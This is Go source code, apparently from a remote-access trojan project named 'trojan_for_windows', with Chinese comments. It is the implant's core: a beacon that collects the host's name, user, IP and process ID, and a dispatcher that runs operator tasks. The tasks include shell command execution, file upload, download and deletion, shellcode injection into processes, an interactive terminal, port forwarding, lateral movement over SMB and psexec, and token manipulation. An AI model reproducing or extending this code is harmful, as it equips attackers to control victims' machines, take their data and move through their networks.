package core

import (
	"net"
	"os"
	"os/user"
	"runtime"
	"strconv"
	"strings"
	"time"

	"trojan_for_windows/config"
)

// GetOsVersion 获取操作系统版本。
func GetOsVersion() string {
	return "Windows"
}

// GetLocalIp 获取本机出口 IP；失败返回“未知”，不 panic。
func GetLocalIp() string {
	conn, err := net.DialTimeout("udp", "www.baidu.com:80", 3*time.Second)
	if err != nil {
		return "未知"
	}
	defer conn.Close()
	addr, ok := conn.LocalAddr().(*net.UDPAddr)
	if !ok {
		return "未知"
	}
	return addr.IP.String()
}

// GetHostInfo 组装上线主机信息（明文结构，由 beaconproto 密封上报）。
func GetHostInfo() Hostinfo {
	hostname, _ := os.Hostname()
	username := ""
	if u, err := user.Current(); err == nil && u != nil {
		username = u.Username
	}
	beaconID := CurrentBeaconID()
	var h Hostinfo
	h.Id = beaconID
	h.BeaconId = beaconID
	h.Hostname = hostname
	h.Username = username
	h.OsVersion = GetOsVersion()
	h.OsType = runtime.GOOS
	h.Cpu = runtime.GOARCH
	h.LocalIp = GetLocalIp()
	h.RemoteIp = "none"
	h.CodeType = "Golang"
	h.SleepTime = strconv.Itoa(CurrentSleep())
	h.AliveTime = 0
	h.Remark = "暂无备注"
	h.Current_Process = strconv.Itoa(os.Getpid())
	h.Caps = "proc_inject_v1,proc_clone_v1,proc_list_v2,proc_kill_v1,http_profile_v2,sched_v1,dp_key_v1,file_cred_v1,proxy_stream_key_v1,proxy_socks_v1,proxy_relay_v1,data_cipher_v3,file_proto_v2,lateral_parent_v1,lateral_tcp_v1,lateral_smb_v1,lateral_exec_psexec_v1,token_ops_v1,bof_pe_v1,plugin_ctl_v1"
	h.JitterPercent = config.PROFILE.JitterPercent
	return h
}

// task_deal 处理服务端下发的任务。
func task_deal(newkey string, task_type string, task_time int64, task_content string) string {
	if task_type == "0x001" {
		rst := "主机下线成功！"
		TaskRetInfo(newkey, rst, task_time)
		markOut()
		return ""
	} else if task_type == "0x002" {
		sleep, err_time := strconv.Atoi(task_content)
		if err_time != nil {
			TaskRetInfo(newkey, "更新睡眠时间失败！", task_time)
			return ""
		}
		SetSleep(sleep)
		rst := "更新睡眠时间成功！当前睡眠时间为：" + strconv.Itoa(CurrentSleep()) + " 秒"
		TaskRetInfoSleep(newkey, rst, task_time, CurrentSleep())
		return ""
	} else if task_type == "0xA1" {
		runTask(newkey, task_time, func() { CommandExec(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xA2" {
		runTask(newkey, task_time, func() { GetProcessList(newkey, task_type, task_time) })
	} else if task_type == "0xA4" {
		runTask(newkey, task_time, func() { GetDir(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xA5" {
		// 内容格式：文件节点数据面地址|临时拉取凭据|落地文件名|目标目录
		fileinfo := strings.SplitN(task_content, "|", 4)
		if len(fileinfo) < 4 {
			TaskRetInfo(newkey, "文件上传任务参数错误", task_time)
			return ""
		}
		server, credential, filename, target_path := fileinfo[0], fileinfo[1], fileinfo[2], fileinfo[3]
		// 传输方式在编译期定死（config.FILE_TRANSPORT）：产物里只有一条路径。
		runTask(newkey, task_time, func() { GetFileOnServer(newkey, task_type, task_time, target_path, filename, credential, server) })
	} else if task_type == "0xA6" {
		// 内容格式：资源中心地址|临时上传凭据|目标文件路径
		fileinfo := strings.SplitN(task_content, "|", 3)
		if len(fileinfo) < 3 {
			TaskRetInfo(newkey, "文件下载任务参数错误", task_time)
			return ""
		}
		server, credential, target_path := fileinfo[0], fileinfo[1], fileinfo[2]
		// 传输方式在编译期定死（config.FILE_TRANSPORT）：产物里只有一条路径。
		runTask(newkey, task_time, func() { UpFileToServer(newkey, task_type, task_time, target_path, server, credential) })
	} else if task_type == "0xA7" {
		runTask(newkey, task_time, func() { DelFile(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xA8" {
		runTask(newkey, task_time, func() { LoadPlugin(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xA3" {
		// 进程克隆：地址|HTTP拉取路由|临时拉取凭据|PID|载荷sha256
		runTask(newkey, task_time, func() { CloneProcess(newkey, task_time, task_content) })
	} else if task_type == "0xA9" {
		runTask(newkey, task_time, func() { ZipFile(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xAA" {
		runTask(newkey, task_time, func() { KillProcess(newkey, task_time, task_content) })
	} else if task_type == "0xB0" {
		runTask(newkey, task_time, func() { Rename(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xB1" {
		runTask(newkey, task_time, func() { MakeDir(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xB2" {
		runTask(newkey, task_time, func() { ExecFile(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xB3" {
		// 超级终端：直连任务内容指定的独立终端节点（pty_worker）。
		runTask(newkey, task_time, func() { PTY(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xB4" {
		// 分段进程注入：地址|HTTP拉取路由|临时拉取凭据|PID|载荷sha256
		runTask(newkey, task_time, func() { InjectShellcode(newkey, task_time, task_content) })
	} else if task_type == "0xB5" {
		// 端口转发：直连代理节点控制 WS；控制ws地址|16位key|目标地址|转发ID
		runTask(newkey, task_time, func() { Proxy(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xB6" {
		runTask(newkey, task_time, func() { LateralLink(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xB7" {
		runTask(newkey, task_time, func() { LateralUnlink(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xB8" {
		runTask(newkey, task_time, func() { LateralExec(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xB9" {
		runTask(newkey, task_time, func() { LateralToken(newkey, task_type, task_time, task_content) })
	} else if task_type == "0xAB" {
		// 插件治理：list 列出运行中插件，kill|<编号> 终止指定插件。
		runTask(newkey, task_time, func() { PluginControl(newkey, task_time, task_content) })
	} else {
		TaskRetInfo(newkey, "不支持该功能", task_time)
	}
	return ""
}
